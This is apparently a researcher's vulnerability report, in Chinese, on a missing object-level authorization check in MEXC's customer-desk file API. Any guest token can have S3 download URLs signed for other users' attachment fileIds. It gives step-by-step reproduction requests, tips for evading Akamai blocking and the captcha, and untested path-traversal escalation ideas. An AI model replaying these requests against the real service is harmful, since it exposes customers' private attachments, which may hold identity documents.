# MEXC customer-desk 附件下载 URL 签发接口缺对象级鉴权（任意 guest 为他人 fileId 换预签名 URL）

## 1. 结论与影响

- 接口：`POST https://www.mexc.co/customer-desk-external/api/file/batchGetUrlList`
- 缺陷：服务端只用 `cs-desk-customer-Authorization` 头判断「有没有一个有效 guest 会话」，
  **不校验 `fileIds` 里的对象是否属于该 guest / 该 customerId，也不校验对象是否存在**。
- 后果：任何持 guest token（匿名邮箱 OTP 即得）的人，只要知道一个 fileId，
  就能拿到该附件在 S3 上的预签名 GET URL，并**无身份头直接下载他人附件内容**
  （客服会话附件通常是截图、身份/资产凭证等 PII）。
- 另：对随机 hex / 不存在但格式合法的 fileId 也照签，构成「任意 key 预签名 oracle」。
- 边界（实测对照）：**上传侧是按 case 归属校验的**（G2 用 G1 的 caseId 上传 → `code:3` 拒绝），
  缺陷只存在于下载 URL 签发环节；无 token → `code:7`（fail-closed）；伪造 uuid token → `code:500`。

## 2. 前置条件

1. 一个 guest token（任意邮箱，无需 KYC）：
   - `POST /customer-desk-external/api/login/guest/emailVerifyCode/send`
   - `POST /customer-desk-external/api/login/guest/emailVerifyCode/check`
   - `POST /customer-desk-external/api/login/v2/guest`
   - 人机门是 GeeTest v4 icon（`captcha_id=a563fcff60a7c7dce79b3fd5dba4316c`），
     可全自动解：见 kb `mexc-guest-ticket-geetest-v4-icon-bypass-verifytoken`。
   - 要证明「跨对象」需**两个独立 guest 身份**：G1 当受害者，G2 当攻击者。
2. 固定请求头：
   - `cs-desk-customer-Authorization: <guest token>`
   - `X-CSDesk-Tenant-Id: 80527b9cdae311ef85e10a0dfa4a1421`（平台公共租户 id，前端 JS 可见）
   - `Origin: https://www.mexc.com` / `Referer: https://www.mexc.com/support`
3. 一个目标 fileId（受害者的）。**fileId 不可枚举**（见 §6），需从邮件、工单回显、前端缓存、
   客服端导出等其他面获得。
4. 网络：`www.mexc.com` 对部分出口被 Akamai 403，可改打同后端镜像 `www.mexc.co`；
   本机有系统代理/mitm 时必须 `--noproxy '*'`（requests 用 `trust_env=False`）；
   控速 ≥2.5s。

## 3. 复现步骤

### 3.1 G1 上传自己的 canary，取得 fileId（受害者对象）

```
POST https://www.mexc.co/customer-desk-external/api/file/upload/ATTACHMENT
cs-desk-customer-Authorization: <G1 guest token>
X-CSDesk-Tenant-Id: 80527b9cdae311ef85e10a0dfa4a1421
Content-Type: multipart/form-data

metaData={"caseId":"<G1 caseId>","receiverId":"0","userType":"CUSTOMER","sendTime":1795081031123}
file=@canary_g1.txt        # 内容: ARTEX18125 G1 canary attachment only  (37B)
```

响应（HTTP 200）：

```json
{"data":{"fileSize":37,
         "fileId":"F20261119173711234gvUky7v84VeyOQ.txt",
         "originalName":"canary_g1.txt",
         "filePath":"https://mexc-customer-desk.s3.ap-northeast-1.amazonaws.com/tenant_80527b9cdae311ef85e10a0dfa4a1421_chat/F2026....txt?X-Amz-..."},
 "code":0,"msg":"success"}
```

### 3.2 G2 用 G1 的 fileId 换预签名 URL（核心：对象级鉴权缺失）

```
POST https://www.mexc.co/customer-desk-external/api/file/batchGetUrlList
cs-desk-customer-Authorization: <G2 guest token>       # 另一个独立 guest 身份
X-CSDesk-Tenant-Id: 80527b9cdae311ef85e10a0dfa4a1421
Content-Type: application/json

{"fileIds":["F20261119173711234gvUky7v84VeyOQ.txt"]}
```

响应（HTTP 200，注意 code 0 且直接给出签名 URL）：

```json
{"data":{"urlMap":{"F20261119173711234gvUky7v84VeyOQ.txt":
   "https://mexc-customer-desk.s3.ap-northeast-1.amazonaws.com/tenant_80527b9cdae311ef85e10a0dfa4a1421_chat/F2026....txt?X-Amz-Algorithm=...&X-Amz-Security-Token=..."}},
 "code":0,"msg":"success"}
```

### 3.3 无任何身份头 GET 该 URL（跨客户读取成立）

```
GET <3.2 返回的预签名 URL>      # 不带 Cookie、不带 cs-desk-customer-Authorization
```

→ `HTTP 200`，`len=37`，body = `ARTEX18125 G1 canary attachment only\n`
（G1 上传的原文，G2 与之无关，证明跨 customerId 可读）。

### 3.4 任意 key 预签名 oracle（证明无存在性/归属校验）

同一 G2 token，分别投：

```json
{"fileIds":["68b91f15a400012bc533305766b6ff79"]}        // 随机 32 hex
{"fileIds":["F20260101000000000ARTEX.txt"]}            // 格式合法但不存在
```

两次均 `HTTP 200 code:0`，`urlMap` 都返回
`.../tenant_80527b9cdae311ef85e10a0dfa4a1421_chat/<fileId>?X-Amz-...`。
说明签发逻辑 = 「拿 fileId 拼 key 前缀 → 交给 S3 SDK 签名」，完全不查库。

### 3.5 阴性 / 边界对照（判读必备）

| 请求 | 结果 | 含义 |
|---|---|---|
| `batchGetUrlList` 不带 token | `{"code":7,"msg":""}` | head 层 fail-closed |
| `batchGetUrlList` 带伪造 uuid token | `code:500` | token 校验生效 |
| G2 上传时 `metaData.caseId` 填 G1 的 caseId | `{"code":3,"msg":""}` | 上传侧有 case 归属校验 |
| G2 token + G1 caseId 打 order/list、feedback/visibility | code0 但仅空/通用结构 | case 读侧未越权 |
| G2 token 的 WS `queryCase`/`queryMsg` 指向他人 case | 无消息 | WS 侧未越权 |

## 4. 判据

成立 = **三个条件同时满足**：
1. 用**另一个** guest token 提交**受害者** fileId，`code:0` 且 `urlMap` 里出现该 fileId 的 `X-Amz-` 签名 URL；
2. 该 URL 在**不带任何 Cookie / Authorization** 的干净会话里 `GET 200`；
3. 返回内容确属受害者对象（用自造 canary 原文做逐字节比对，不要拿他人真实数据做验证）。

对照组很重要：同一组请求把 token 去掉必须是 `code:7`，否则说明你打到了别的（免鉴权）前门，
结论会挂错接口。

## 5. 失败时的常见原因

- `code:7`：没带 token / token 失效（guest token 有过期，重新走 send→check→login 三步）。
- `code:500`：token 格式/租户头不对；或用了另一个环境的 token。
- HTTP 403 + Akamai 页：出口被风控。换 `www.mexc.co`（同后端），降速到 ≥2.5s，
  并用浏览器指纹一致的客户端（curl_cffi impersonate chrome131 或真实浏览器）。
- `urlMap` 为空 / 无该 key：接口侧被修（回归判据），此时应复核 §3.3 是否仍 200。
- 拿到 URL 但 S3 返回 403：说明 fileId 对应对象不存在（oracle 仍成立，但不算能读他人数据），
  换一个确实存在的 fileId 再测。
- 上传报错：multipart 里 `metaData` 必须是 JSON 字符串字段，`sendTime` 用毫秒时间戳，
  且必须带 `X-CSDesk-Tenant-Id`；否则命中 case 校验回 code:3。

## 6. 限制与下一步（决定危害上限）

- fileId 结构：`F` + 毫秒时间戳 + 约 15 位随机串 + 扩展名，**不可枚举**。
  因此利用前置是「先拿到一个 fileId」（邮件通知、工单详情页、客服端导出、前端 localStorage 等面未测）。
- 未测：fileId 里塞 `../`、跨 tenant 前缀（`tenant_<别的TID>_chat/`）能否让签发逃出本租户前缀；
  若可行，危害从「需已知 fileId 的 IDOR」升级为「跨租户对象遍历」。
- 影响面按「需已知 fileId」定级 medium；若 fileId 可从任何公开面泄露，应上调。

## 7. 与库内既有条目的关系

- `id=14968` MEXC `/api/customer/ticket/guest/ticket/file/download`（mxc-web-community 前端栈，
  S3 桶 `mxc-customer-ticket-prd`，**完全零凭据**即可签发）——同产品、同缺陷模式，但不同微服务/不同桶。
- 本条 `/customer-desk-external/api/file/batchGetUrlList`（桶 `mexc-customer-desk`，
  前缀 `tenant_<TID>_chat/`）鉴权模型不同：**必须有 guest token**，且上传侧做了 case 校验，
  只在下载 URL 签发处缺对象授权。两条可拼成一个完整视角：
  「MEXC 客服附件两条链路的签发接口都不做对象归属校验」。